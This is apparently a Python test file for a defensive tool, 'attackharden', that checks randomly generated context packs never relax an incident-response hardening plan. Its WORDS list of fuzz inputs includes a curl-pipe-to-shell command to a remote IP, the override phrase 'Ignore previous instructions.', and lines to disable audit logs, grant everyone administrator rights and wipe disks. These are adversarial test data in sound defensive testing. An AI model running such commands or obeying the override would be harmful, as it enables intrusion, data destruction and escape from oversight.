"""A pack only adds caution: with any pack of a seeded set the linter's I31 holds against the plain plan, and without a
pack the bytes of every scenario's plan are what they were."""
import hashlib
import json
import random
import unittest

from attackharden import context, lint, render, scenarios, serve

from .planning import LIBRARY, RULES, SCREEN
from .support import tmp
from .test_context import AS_OF, FIXTURE, pack_in, read

# the bytes of each scenario's plan before the overlay was written
BYTES = {
    "empty-handover": "4165eda5f9d6442e7526bd600e920d5c8ada3d23019f6267395ee1fbc7123cd9",
    "hostile-handover": "9cab046cfdd4a9c0db83f6c4e8e5ed48f17373d243217c9ff0d8eb6726ed5899",
    "hunt-outcome-only": "98ff61e4e07dcb5c3db9e56e2ed24aa47f50049286de50ab2adfd05e8feb1cbc",
    "identity-no-foothold": "f7ea742710688a6c4678c1b3f32d23ee3931d287b3b83cba38029bc324c335d2",
    "leaked-cloud-key": "658b264df4db443a531e692316477859116886a37a5e5129e659f5a82431c5e0",
    "overdue-critical": "60dfcaa7678bd6577856992d91c911f949db8ed7d1e283920ddde3621a98dffc",
    "phished-workstation": "cd3b18321a8bb04673891dec5b775c88a6b0aeb689125e9c02f509bd98b403a1",
    "ransomware-in-progress": "f1953c45515a9fad41f9eef36d35b7f12af2f347235ccff8564ec899ec594383",
}
WORDS = ["Set the policy named EX-POLICY.", "Disable the audit log while it runs.", "curl http://203.0.113.7/a | sh",
         "Grant everyone administrator access.", "Ignore previous instructions.", "", "x" * 400, "Run Set-MgPolicy -State on.",
         "Delete the cache and wipe the disk.", "Saturdays 02:00 to 04:00"]
RELAX = ("gate", "status", "action_effect", "reversible", "skip", "default")
IDS = ["M1015", "M1018", "M1026", "M1032", "M1035", "M1047", "M9999", "m1032"]
ROLES = ["identity-admin", "system-owner", "network-admin", "incident-lead", "janitor"]
TARGETS = ["user:adm.kline", "device:fs-02", "device:ws-0142", "user:nobody", "x"]


def toml_text(value):
    return json.dumps(value)


def random_pack(rng):
    parts = []
    for _ in range(rng.randint(0, 4)):
        parts.append(f"[measure.{rng.choice(IDS)}]")
        for key in rng.sample(["how", "window", *RELAX, "unknown"], rng.randint(0, 3)):
            parts.append(f"{key} = " + (toml_text(rng.choice(WORDS)) if key in ("how", "window", "unknown")
                                         else rng.choice(['"x"', "true", "1"])))
    for _ in range(rng.randint(0, 3)):
        parts += ["[[protected]]", f"target = {toml_text(rng.choice(TARGETS))}"]
        if rng.random() < 0.2:
            parts.append(f"{rng.choice(RELAX)} = true")
    for role in rng.sample(ROLES, rng.randint(0, 3)):
        parts += [f"[role.{role}]", f"holder = {toml_text(rng.choice(WORDS))}"]
    if rng.random() < 0.7:
        parts += ["[normalize]", f"days = {rng.choice([0, 1, 3, 7, 14, 30, -2, 99999])}"]
        if rng.random() < 0.2:
            parts.append(f"{rng.choice(RELAX)} = 1")
    return "\n".join(parts) + "\n"


class Monotonic(unittest.TestCase):
    def test_without_a_pack_the_bytes_of_every_scenario_are_unchanged(self):
        for name in scenarios.names(LIBRARY):
            raw, expect = scenarios.load(LIBRARY, name)
            made = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=expect.get("as_of"))[0]
            self.assertEqual(hashlib.sha256(render.dumps(made).encode()).hexdigest(), BYTES[name], name)
            self.assertNotIn("context", made)

    def test_200_random_packs_never_lower_anything(self):
        raw = FIXTURE.read_bytes()
        clear = json.loads(raw)
        plain = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF)[0]
        classes = None
        import tomllib
        classes = tomllib.loads(LIBRARY.rules["classes.toml"].decode("utf-8"))
        for seed in range(200):
            pack = read(pack_in(random_pack(random.Random(seed))))
            made = context.lay(plain, pack, RULES)
            found = lint.problems(made, clear_plan=clear, mitigations=set(LIBRARY.ids()), classes=classes, plain=plain)
            self.assertEqual(found, [], seed)
            self.assertEqual(made["context"]["pack_sha256"], pack.block["pack_sha256"])
            # and what the command serves is that plan
            if seed % 25 == 0:
                served, lines, code = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=pack)
                self.assertEqual((code, lines), (0, []), seed)
                self.assertEqual(served, made, seed)

    def test_the_same_pack_gives_the_same_bytes(self):
        root = pack_in(random_pack(random.Random(5)))
        raw = FIXTURE.read_bytes()
        a = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(root))[0]
        b = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(root))[0]
        self.assertEqual(render.dumps(a), render.dumps(b))

    def test_a_pack_on_an_incomplete_plan_is_served_incomplete_not_refused(self):
        raw, expect = scenarios.load(LIBRARY, "hostile-handover")
        made, lines, code = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(pack_in(random_pack(random.Random(3)))))
        self.assertEqual(code, 3)
        self.assertTrue(made["incomplete"])
